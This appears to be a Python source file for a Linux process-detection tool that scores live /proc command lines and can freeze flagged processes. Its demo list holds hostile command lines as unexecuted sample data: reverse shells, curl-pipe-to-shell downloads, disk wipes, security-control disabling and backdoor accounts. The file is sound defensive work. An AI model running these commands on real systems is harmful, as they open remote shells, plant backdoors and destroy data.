"""Realtime detection feed over live local processes.

`aegisx live` polls `/proc` for real running processes — the same bounded argv
snapshot evidence the agent's snapshot collector produces — turns each new process
into a `process.command_line_observed` Event, and runs it through the real
detection engine (`create_default_engine()`). Detections print as processes start.

This executes nothing and writes nothing to the journal or PostgreSQL. It is the
snapshot/argv evidence path (not eBPF), so a process that starts and exits between
polls can be missed; the agent's own snapshot cadence is slower still (30s default).
`--demo` replays a fixed set of sample observations through the same engine without
reading `/proc`, for explaining the score/severity spectrum offline.
"""

from __future__ import annotations

import argparse
import os
import time
from datetime import UTC, datetime
from uuid import uuid4

from aegisx_api.detection.behavior_risk import BEHAVIOR_DIMENSIONS
from aegisx_api.detection.defaults import create_default_engine
from aegisx_api.detection.engine import DetectionEngine
from aegisx_api.detection.types import DetectionResult
from aegisx_api.models.event import Event
from aegisx_api.operator.correlate import DetectionRecord, SequenceCorrelator, render_sequence
from aegisx_api.operator.notify import DEFAULT_NOTIFY_THRESHOLD, AlertNotifier, send_test
from aegisx_api.operator.respond import DEFAULT_FREEZE_THRESHOLD, Responder

PROMOTION_THRESHOLD = 80  # strong-command Incident promotion score (see behavior_policy.py)
_CLK_TCK = os.sysconf("SC_CLK_TCK")

_RESET = "\033[0m"
_BOLD = "\033[1m"
_DIM = "\033[2m"
_SEV_COLOR = {
    "informational": "\033[90m",
    "low": "\033[36m",
    "medium": "\033[33m",
    "high": "\033[35m",
    "critical": "\033[1;31m",
}


def _boot_epoch() -> float:
    try:
        with open("/proc/stat", encoding="ascii") as handle:
            for line in handle:
                if line.startswith("btime "):
                    return float(line.split()[1])
    except OSError:
        pass
    return time.time()


def command_event(
    argv: list[str],
    executable: str,
    *,
    pid: int,
    ppid: int,
    uid: int,
    started_at: datetime,
) -> Event:
    """Build a process.command_line_observed Event from snapshot-shaped fields."""
    name = (argv[0].rsplit("/", 1)[-1] or "proc")[:255] if argv else "proc"
    return Event(
        id=uuid4(),
        device_id=uuid4(),
        schema_version=1,
        timestamp=datetime.now(UTC),
        event_type="process.command_line_observed",
        source="process_snapshot",
        severity_hint="normal",
        metadata_={},
        process_id=pid,
        executable=executable,
        data={
            "pid": pid,
            "ppid": ppid,
            "name": name,
            "executable": executable,
            "uid": uid,
            "started_at": started_at.isoformat(),
            "command_line": argv[:64],
            "command_line_complete": True,
        },
    )


class _ProcInfo:
    __slots__ = ("argv", "exe", "pid", "ppid", "start_ticks", "started_at", "uid")

    def __init__(self, pid: int, boot_epoch: float) -> None:
        self.pid = pid
        with open(f"/proc/{pid}/cmdline", "rb") as handle:
            parts = [p.decode("utf-8", "replace") for p in handle.read().split(b"\x00") if p]
        if not parts:
            raise ValueError("kernel thread or no argv")
        self.argv = parts[:64]
        exe = os.readlink(f"/proc/{pid}/exe")
        self.exe = exe.removesuffix(" (deleted)")
        self.ppid = 0
        self.uid = 0
        with open(f"/proc/{pid}/status", encoding="ascii", errors="replace") as handle:
            for line in handle:
                if line.startswith("PPid:"):
                    self.ppid = int(line.split()[1])
                elif line.startswith("Uid:"):
                    self.uid = int(line.split()[1])
        with open(f"/proc/{pid}/stat", encoding="ascii", errors="replace") as handle:
            self.start_ticks = int(handle.read().rpartition(")")[2].split()[19])
        self.started_at = datetime.fromtimestamp(boot_epoch + self.start_ticks / _CLK_TCK, UTC)

    def key(self) -> tuple[int, int]:
        return (self.pid, self.start_ticks)

    def event(self) -> Event:
        return command_event(
            self.argv,
            self.exe,
            pid=self.pid,
            ppid=self.ppid,
            uid=self.uid,
            started_at=self.started_at,
        )


def _scan(boot_epoch: float) -> list[_ProcInfo]:
    found: list[_ProcInfo] = []
    for entry in os.listdir("/proc"):
        if not entry.isdigit():
            continue
        try:
            found.append(_ProcInfo(int(entry), boot_epoch))
        except (OSError, ValueError, IndexError):
            continue  # vanished, unreadable, or kernel thread
    return found


def _format(pid: int, command: str, results: list[DetectionResult]) -> str:
    now = time.strftime("%H:%M:%S")
    if len(command) > 60:
        command = command[:57] + "..."
    parts = []
    escalate = False
    for result in results:
        color = _SEV_COLOR.get(result.severity, "")
        tag = ""
        if result.score_contribution >= PROMOTION_THRESHOLD:
            tag = f"  {_BOLD}⚑ Incident (OPEN/UNDETERMINED){_RESET}"
            escalate = True
        parts.append(
            f"{color}{result.rule_id} score={result.score_contribution} "
            f"{result.severity.upper()}{_RESET}{tag}"
        )
    marker = f"{_BOLD}\033[1;31m●{_RESET}" if escalate else "\033[33m●\033[0m"
    return f"{marker} {now}  pid={pid:<7} {_BOLD}{command}{_RESET}\n      → " + "  ".join(parts)


_PY_SHELL = (
    "import socket,subprocess,os;s=socket.socket();s.connect(('127.0.0.1',4444));"
    "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);subprocess.call(['/bin/sh','-i'])"
)

# (label, argv, executable|None, is_benign). argv forms mirror the locked rule
# test cases; nothing here is executed — each is only turned into an Event and
# scored, so the full danger spectrum is safe to demonstrate.
_DEMO_ROWS: list[tuple[str, list[str], str | None, bool]] = [
    ("bash reverse shell → /dev/tcp",
     ["bash", "-c", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"], None, False),
    ("netcat exec shell", ["nc", "10.0.0.1", "4444", "-e", "/bin/sh"], None, False),
    ("socat TCP EXEC:/bin/bash",
     ["socat", "TCP:10.0.0.1:4444", "EXEC:/bin/bash"], None, False),
    ("python socket shell", ["python3", "-c", _PY_SHELL], None, False),
    ("curl … | sh (download pipe)",
     ["sh", "-c", "curl -fsSL https://example.invalid/a | sh"], None, False),
    ("base64 -d | bash (decode pipe)",
     ["bash", "-c", "printf c2FmZQ== | base64 -d | bash"], None, False),
    ("dd of=/dev/sda (raw-device overwrite)",
     ["dd", "if=/dev/zero", "of=/dev/sda", "bs=1M"], None, False),
    ("rm -rf --no-preserve-root /",
     ["rm", "-rf", "--no-preserve-root", "/"], None, False),
    ("auditctl -e 0 (audit disable)", ["auditctl", "-e", "0"], None, False),
    ("setenforce 0 (SELinux disable)", ["setenforce", "0"], None, False),
    ("ufw disable (firewall)", ["ufw", "disable"], None, False),
    ("chmod u+s /bin/bash (setuid shell)", ["chmod", "u+s", "/bin/bash"], None, False),
    ("useradd -o -u 0 support (dup UID 0)",
     ["useradd", "-o", "-u", "0", "-g", "0", "support"], None, False),
    ("echo KEY >> ~/.ssh/authorized_keys",
     ["sh", "-c", "echo ssh-ed25519 AAAAKEY op >> /root/.ssh/authorized_keys"], None, False),
    ("xmrig stratum+tcp (miner)",
     ["xmrig", "-o", "stratum+tcp://127.0.0.1:3333", "-u", "w"], None, False),
    ("chattr +i /usr/local/bin/agent (immutable)",
     ["chattr", "+i", "/usr/local/bin/agent"], None, False),
    ("unset HISTFILE (history disable)", ["bash", "-c", "unset HISTFILE"], None, False),
    # Benign look-alikes — must stay quiet (no detection, no popup):
    ("setenforce 1 (benign)", ["setenforce", "1"], None, True),
    ("useradd -m -s /bin/bash alice (benign)",
     ["useradd", "-m", "-s", "/bin/bash", "alice"], None, True),
    ("socat TCP:… - (benign relay)", ["socat", "TCP:10.0.0.1:4444", "-"], None, True),
]


def _feed_correlator(
    correlator: SequenceCorrelator,
    printed: dict[int, int],
    pid: int,
    ppid: int,
    command: str,
    results: list[DetectionResult],
    ts: float,
) -> None:
    sequence = None
    for result in results:
        dimension = BEHAVIOR_DIMENSIONS.get(result.rule_id, result.rule_id)
        found = correlator.add(
            DetectionRecord(
                pid, ppid, result.rule_id, dimension,
                result.score_contribution, result.severity, command, ts,
            )
        )
        sequence = found or sequence
    if sequence is not None:
        root = min(sequence.pids)
        # Re-announce a sequence only when a new attack stage joins it, not on
        # every extra step in a stage already shown.
        if len(sequence.stages) > printed.get(root, 0):
            printed[root] = len(sequence.stages)
            print(render_sequence(sequence))


def _demo_events() -> list[tuple[str, Event, bool]]:
    start = datetime(2026, 11, 14, 3, 0, 0, tzinfo=UTC)
    rows: list[tuple[str, Event, bool]] = []
    for offset, (label, argv, executable, benign) in enumerate(_DEMO_ROWS):
        # Dangerous rows form one lineage: the reverse shell (first, pid 4000) is the
        # parent, the rest are its children, so correlation groups them into one
        # attack sequence. Benign rows stay parented to init and uncorrelated.
        ppid = 1 if (benign or offset == 0) else 4000
        event = command_event(
            argv,
            executable or f"/usr/bin/{argv[0]}",
            pid=4000 + offset,  # distinct pid so each alert fires (dedup is per pid)
            ppid=ppid,
            uid=1000,
            started_at=start,
        )
        rows.append((label, event, benign))
    return rows


def _print_header() -> None:
    print(
        f"{_BOLD}AegisX live detection{_RESET} {_DIM}— real engine over live /proc; "
        f"nothing executed or written{_RESET}"
    )


def run_live(
    *,
    interval: float,
    show_clean: bool,
    once: bool,
    demo: bool,
    notifier: AlertNotifier | None = None,
    responder: Responder | None = None,
    action_notifier: AlertNotifier | None = None,
) -> int:
    engine = create_default_engine()

    if demo:
        _print_header()
        print(f"{_DIM}--demo: replaying sample observations through the engine (no /proc).{_RESET}")
        if notifier is not None:
            channel = "desktop popup + log" if notifier.desktop_available else "log only"
            print(
                f"{_DIM}--notify: alerting on score >= {notifier.threshold} "
                f"via {channel}{_RESET}"
            )
        correlator = SequenceCorrelator()
        printed: dict[int, int] = {}
        for step, (label, event, _) in enumerate(_demo_events()):
            results = engine.evaluate(event)
            if results:
                pid = event.process_id or 0
                print(_format(pid, label, results))
                ppid = int(event.data.get("ppid", 1)) if isinstance(event.data, dict) else 1
                _feed_correlator(correlator, printed, pid, ppid, label, results, float(step))
                if notifier is not None and notifier.notify(pid, label, results):
                    time.sleep(0.35)  # let each popup surface instead of stacking at once
            else:
                print(f"{_DIM}  {label}  → no detection{_RESET}")
        if notifier is not None:
            print(f"{_DIM}{notifier.summary()}{_RESET}")
        return 0

    boot_epoch = _boot_epoch()
    counters = {"procs": 0, "detections": 0, "incident": 0}
    _print_header()
    if notifier is not None:
        channel = "desktop popup + log" if notifier.desktop_available else "log only"
        print(
            f"{_DIM}response: alerting on score >= {notifier.threshold} via {channel} "
            f"→ {notifier.log_path}{_RESET}"
        )
    if responder is not None:
        mode = (f"{_BOLD}\033[1;31mARMED — đóng băng thật{_RESET}" if responder.arm
                else "dry-run (chỉ quan sát, chưa chặn)")
        print(f"{_DIM}response: freeze (SIGSTOP) khi score >= {responder.threshold} "
              f"[{mode}{_DIM}] → {responder.log_path}{_RESET}")

    correlator = SequenceCorrelator()
    corr_printed: dict[int, int] = {}
    seen: set[tuple[int, int]] = set()
    baseline_hits = 0
    for proc in _scan(boot_epoch):
        seen.add(proc.key())
        counters["procs"] += 1
        results = engine.evaluate(proc.event())
        if results:
            baseline_hits += 1
            counters["detections"] += 1
            print(_format(proc.pid, " ".join(proc.argv), results))
    print(f"{_DIM}baseline: {len(seen)} live processes, {baseline_hits} with detections.{_RESET}")
    if once:
        return 0
    print(f"{_DIM}watching for new processes — run commands in another terminal (Ctrl+C){_RESET}")

    try:
        while True:
            time.sleep(interval)
            tick_new = 0
            for proc in _scan(boot_epoch):
                key = proc.key()
                if key in seen:
                    continue
                seen.add(key)
                tick_new += 1
                counters["procs"] += 1
                results = engine.evaluate(proc.event())
                if results:
                    counters["detections"] += 1
                    if any(r.score_contribution >= PROMOTION_THRESHOLD for r in results):
                        counters["incident"] += 1
                    command = " ".join(proc.argv)
                    print(_format(proc.pid, command, results))
                    _feed_correlator(
                        correlator, corr_printed, proc.pid, proc.ppid,
                        command, results, time.monotonic(),
                    )
                    if notifier is not None:
                        notifier.notify(proc.pid, command, results)
                    if responder is not None:
                        outcome = responder.consider(proc.pid, command, results)
                        if outcome == "frozen":
                            print(f"      {_BOLD}\033[1;31m⏸ ĐÃ ĐÓNG BĂNG pid {proc.pid} "
                                  f"(SIGSTOP, đảo ngược được){_RESET}")
                            if action_notifier is not None:
                                action_notifier.notify_action(
                                    "🛡 AegisX đã đóng băng tiến trình nguy hiểm",
                                    f"pid {proc.pid} (SIGSTOP, đảo ngược được)\n{command[:120]}",
                                )
                        elif outcome == "would-freeze":
                            print(f"      {_SEV_COLOR['high']}⏸ sẽ đóng băng pid {proc.pid} "
                                  f"(dry-run — thêm --arm để chặn thật){_RESET}")
                elif show_clean:
                    stamp = time.strftime("%H:%M:%S")
                    clean_cmd = " ".join(proc.argv)[:70]
                    print(f"{_DIM}  {stamp}  pid={proc.pid:<7} {clean_cmd}  → clean{_RESET}")
            heartbeat = (
                f"\r{_DIM}[{time.strftime('%H:%M:%S')}] watching… "
                f"processes={counters['procs']} detections={counters['detections']} "
                f"incident-escalations={counters['incident']} (new: {tick_new}){_RESET}   "
            )
            print(heartbeat, end="", flush=True)
    except KeyboardInterrupt:
        print(
            f"\n{_BOLD}stopped.{_RESET} processes={counters['procs']} "
            f"detections={counters['detections']} incident-escalations={counters['incident']}"
        )
        if notifier is not None:
            print(f"{_DIM}{notifier.summary()}{_RESET}")
        if responder is not None:
            thawed = responder.thaw_all()
            if thawed:
                print(f"{_DIM}đã thả {thawed} tiến trình bị đóng băng khi thoát.{_RESET}")
            print(f"{_DIM}{responder.summary()}{_RESET}")
        return 130


def add_live_arguments(sub: argparse.ArgumentParser) -> None:
    sub.add_argument("--interval", type=float, default=0.25, help="seconds between /proc scans")
    sub.add_argument("--all", action="store_true", help="also show new processes with no detection")
    sub.add_argument("--once", action="store_true", help="scan current processes once, then exit")
    sub.add_argument("--demo", action="store_true", help="replay sample observations, no /proc")
    sub.add_argument(
        "--notify",
        action="store_true",
        help="push a desktop popup + alert-log line on dangerous detections",
    )
    sub.add_argument(
        "--notify-threshold",
        type=int,
        default=DEFAULT_NOTIFY_THRESHOLD,
        help=f"minimum score to raise an alert (default {DEFAULT_NOTIFY_THRESHOLD})",
    )
    sub.add_argument(
        "--notify-test",
        action="store_true",
        help="send one sample desktop notification and exit",
    )
    sub.add_argument(
        "--respond",
        action="store_true",
        help="freeze (SIGSTOP, reversible) dangerous processes — dry-run unless --arm",
    )
    sub.add_argument(
        "--arm",
        action="store_true",
        help="actually freeze (requires --respond); without it, response is dry-run only",
    )
    sub.add_argument(
        "--respond-threshold",
        type=int,
        default=DEFAULT_FREEZE_THRESHOLD,
        help=f"minimum score to freeze a process (default {DEFAULT_FREEZE_THRESHOLD})",
    )


def run_from_arguments(arguments: argparse.Namespace) -> int:
    if getattr(arguments, "notify_test", False):
        ok = send_test()
        print("sent a test notification." if ok else "notify-send not available; cannot popup.")
        return 0 if ok else 1
    notifier = (
        AlertNotifier(threshold=arguments.notify_threshold)
        if getattr(arguments, "notify", False)
        else None
    )
    responder = (
        Responder(arm=getattr(arguments, "arm", False),
                  threshold=getattr(arguments, "respond_threshold", DEFAULT_FREEZE_THRESHOLD))
        if getattr(arguments, "respond", False)
        else None
    )
    # A freeze must never be silent: when armed, always pop a desktop alert that an
    # action was taken, even if the user did not ask for detection alerts (--notify).
    action_notifier = AlertNotifier() if (responder is not None and responder.arm) else None
    return run_live(
        interval=max(0.05, min(60.0, arguments.interval)),
        show_clean=arguments.all,
        once=arguments.once,
        demo=arguments.demo,
        notifier=notifier,
        responder=responder,
        action_notifier=action_notifier,
    )


def _evaluate(engine: DetectionEngine, event: Event) -> list[DetectionResult]:
    return engine.evaluate(event)
